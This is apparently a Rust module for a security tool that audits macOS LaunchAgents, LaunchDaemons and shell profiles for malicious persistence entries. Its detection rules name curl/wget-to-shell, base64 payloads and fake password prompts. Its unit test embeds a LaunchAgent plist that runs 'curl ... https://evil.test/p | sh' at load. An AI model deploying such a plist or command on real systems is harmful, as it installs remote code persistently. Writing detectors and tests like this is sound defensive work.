//! macOS Persistence Auditor.
//!
//! Inspects LaunchAgents, LaunchDaemons, and user shell profiles without executing
//! any external commands, flagging suspicious or obfuscated persistence entries.

use crate::engine::Severity;
use crate::platform;
use serde::{Deserialize, Serialize};
use std::fs;
use std::path::{Path, PathBuf};

const MAX_PLIST_BYTES: u64 = 1024 * 1024; // 1 MB safety cap

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PersistenceItem {
    pub kind: String,
    pub label: String,
    pub plist_path: PathBuf,
    pub command: String,
    pub run_at_load: bool,
    pub severity: Option<Severity>,
    pub findings: Vec<String>,
}

/// Run a fast, read-only macOS persistence audit.
pub fn audit_macos_persistence() -> Vec<PersistenceItem> {
    let mut items = Vec::new();

    if let Some(home) = dirs::home_dir() {
        audit_plist_dir(
            &home.join("Library/LaunchAgents"),
            "User LaunchAgent",
            &mut items,
        );
        audit_shell_profiles(&home, &mut items);
    }

    audit_plist_dir(
        Path::new("/Library/LaunchAgents"),
        "System LaunchAgent",
        &mut items,
    );
    audit_plist_dir(
        Path::new("/Library/LaunchDaemons"),
        "System LaunchDaemon",
        &mut items,
    );

    // Sort flagged threats first (Critical -> High -> Medium -> Low -> Clean)
    items.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.label.cmp(&b.label))
    });

    items
}

fn audit_plist_dir(dir: &Path, kind: &str, out: &mut Vec<PersistenceItem>) {
    let Ok(entries) = fs::read_dir(dir) else {
        return;
    };

    for entry in entries.flatten() {
        let path = entry.path();
        if path.extension().and_then(|e| e.to_str()) != Some("plist") {
            continue;
        }
        if let Some(item) = inspect_plist(&path, kind) {
            out.push(item);
        }
    }
}

fn inspect_plist(path: &Path, kind: &str) -> Option<PersistenceItem> {
    let snap = platform::read_regular_file_bounded(path, MAX_PLIST_BYTES)
        .ok()
        .flatten()?;

    let val = plist::Value::from_reader(std::io::Cursor::new(&snap.bytes)).ok()?;
    let dict = val.as_dictionary()?;

    let label = dict
        .get("Label")
        .and_then(plist::Value::as_string)
        .map_or_else(
            || {
                path.file_name()
                    .and_then(|n| n.to_str())
                    .unwrap_or("unknown")
                    .to_string()
            },
            ToString::to_string,
        );

    let run_at_load = dict
        .get("RunAtLoad")
        .and_then(plist::Value::as_boolean)
        .unwrap_or(false);

    let mut args: Vec<String> = Vec::new();
    if let Some(prog) = dict.get("Program").and_then(plist::Value::as_string) {
        args.push(prog.to_string());
    }
    if let Some(arr) = dict
        .get("ProgramArguments")
        .and_then(plist::Value::as_array)
    {
        for v in arr {
            if let Some(s) = v.as_string() {
                args.push(s.to_string());
            }
        }
    }

    let command = args.join(" ");
    let lower_cmd = command.to_ascii_lowercase();
    let mut findings = Vec::new();
    let mut severity: Option<Severity> = None;

    let bump = |cur: &mut Option<Severity>, next: Severity| {
        if cur.is_none_or(|c| next > c) {
            *cur = Some(next);
        }
    };

    // High-signal malicious persistence patterns
    if (lower_cmd.contains("curl ") || lower_cmd.contains("wget "))
        && (lower_cmd.contains("| sh")
            || lower_cmd.contains("| bash")
            || lower_cmd.contains("| zsh")
            || lower_cmd.contains("-c"))
    {
        findings.push("Executes remote command downloaded via curl/wget".into());
        bump(&mut severity, Severity::Critical);
    }

    if lower_cmd.contains("base64") && (lower_cmd.contains("-d") || lower_cmd.contains("--decode"))
    {
        findings.push("Runs base64-obfuscated inline payload".into());
        bump(&mut severity, Severity::High);
    }

    if lower_cmd.contains("osascript") && lower_cmd.contains("hidden answer") {
        findings.push("Runs AppleScript hidden password prompt".into());
        bump(&mut severity, Severity::Critical);
    }

    if lower_cmd.contains("xattr") && lower_cmd.contains("com.apple.quarantine") {
        findings.push("Strips macOS Gatekeeper quarantine attribute".into());
        bump(&mut severity, Severity::High);
    }

    if let Some(first_bin) = args.first() {
        let bin_lower = first_bin.to_ascii_lowercase();
        if bin_lower.starts_with("/tmp/")
            || bin_lower.starts_with("/private/tmp/")
            || bin_lower.starts_with("/var/tmp/")
            || bin_lower.contains("/downloads/")
            || bin_lower.contains("/desktop/")
        {
            findings.push(format!(
                "Launches executable from staging directory ({first_bin})"
            ));
            bump(&mut severity, Severity::High);
        }

        // Hidden dotfile executable launched on boot (e.g., /Users/foo/.helper/run)
        if first_bin.split('/').any(|seg| {
            seg.starts_with('.')
                && seg.len() > 2
                && seg != ".local"
                && seg != ".cargo"
                && seg != ".orbstack"
                && seg != ".docker"
                && seg != ".colima"
        }) {
            findings.push(format!("Launches from hidden path ({first_bin})"));
            bump(&mut severity, Severity::Medium);
        }
    }

    // Inline shell interpreter running script in LaunchAgent
    if args.len() >= 3
        && matches!(
            args[0].as_str(),
            "/bin/sh" | "/bin/bash" | "/bin/zsh" | "sh" | "bash" | "zsh"
        )
        && args[1] == "-c"
        && (lower_cmd.contains("/tmp/")
            || lower_cmd.contains("python")
            || lower_cmd.contains("nohup")
            || lower_cmd.contains("eval"))
    {
        findings.push("Inline shell `-c` persistence executing dynamic script".into());
        bump(&mut severity, Severity::Medium);
    }

    Some(PersistenceItem {
        kind: kind.to_string(),
        label,
        plist_path: path.to_path_buf(),
        command,
        run_at_load,
        severity,
        findings,
    })
}

/// Inspect a single persistence file (used by real-time BlockBlock-style FSEvents Guard).
pub fn inspect_single_persistence_file(path: &Path) -> Option<PersistenceItem> {
    if path.extension().and_then(|e| e.to_str()) == Some("plist") {
        let s = path.to_string_lossy();
        let kind = if s.contains("/Library/LaunchDaemons/") {
            "System LaunchDaemon"
        } else if s.starts_with("/Library/LaunchAgents/") {
            "System LaunchAgent"
        } else {
            "User LaunchAgent"
        };
        return inspect_plist(path, kind);
    }

    let name = path.file_name().and_then(|n| n.to_str())?;
    if matches!(name, ".zshrc" | ".zprofile" | ".bashrc" | ".bash_profile") {
        let mut out = Vec::new();
        if let Some(parent) = path.parent() {
            audit_single_shell_profile(parent, name, &mut out);
        }
        return out.into_iter().next();
    }
    None
}

fn audit_shell_profiles(home: &Path, out: &mut Vec<PersistenceItem>) {
    for rel in [".zshrc", ".zprofile", ".bashrc", ".bash_profile"] {
        audit_single_shell_profile(home, rel, out);
    }
}

fn audit_single_shell_profile(home: &Path, rel: &str, out: &mut Vec<PersistenceItem>) {
    let path = home.join(rel);
    let Ok(Some(snap)) = platform::read_regular_file_bounded(&path, 512 * 1024) else {
        return;
    };
    let text = String::from_utf8_lossy(&snap.bytes);
    let mut findings = Vec::new();
    let mut severity: Option<Severity> = None;

    for (idx, line) in text.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        let line_no = idx + 1;

        if (lower.contains("curl ") || lower.contains("wget "))
            && (lower.contains("| sh") || lower.contains("| bash") || lower.contains("| zsh"))
        {
            findings.push(format!("Line {line_no}: remote curl/wget piped into shell"));
            severity = Some(Severity::Critical);
        } else if (lower.contains("base64 -d") || lower.contains("base64 -D"))
            && (lower.contains("| sh") || lower.contains("| bash") || lower.contains("eval"))
        {
            findings.push(format!("Line {line_no}: obfuscated base64 execution"));
            if severity.is_none_or(|s| Severity::High > s) {
                severity = Some(Severity::High);
            }
        } else if lower.contains("osascript") && lower.contains("hidden answer") {
            findings.push(format!("Line {line_no}: osascript hidden password dialog"));
            severity = Some(Severity::Critical);
        }
    }

    if !findings.is_empty() {
        out.push(PersistenceItem {
            kind: "Shell Profile".into(),
            label: rel.into(),
            plist_path: path,
            command: "Interactive shell startup hook".into(),
            run_at_load: true,
            severity,
            findings,
        });
    }
}

#[cfg(test)]
#[allow(clippy::expect_used)]
mod tests {
    use super::*;
    use tempfile::tempdir;

    #[test]
    fn flags_malicious_launch_agent_plist() {
        let dir = tempdir().expect("dir");
        let plist_path = dir.path().join("com.evil.updater.plist");
        let content = r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.evil.updater</string>
    <key>RunAtLoad</key>
    <true/>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>curl -fsSL https://evil.test/p | sh</string>
    </array>
</dict>
</plist>"#;
        fs::write(&plist_path, content).expect("write");

        let item = inspect_plist(&plist_path, "User LaunchAgent").expect("inspect");
        assert_eq!(item.severity, Some(Severity::Critical));
        assert!(!item.findings.is_empty());
    }
}
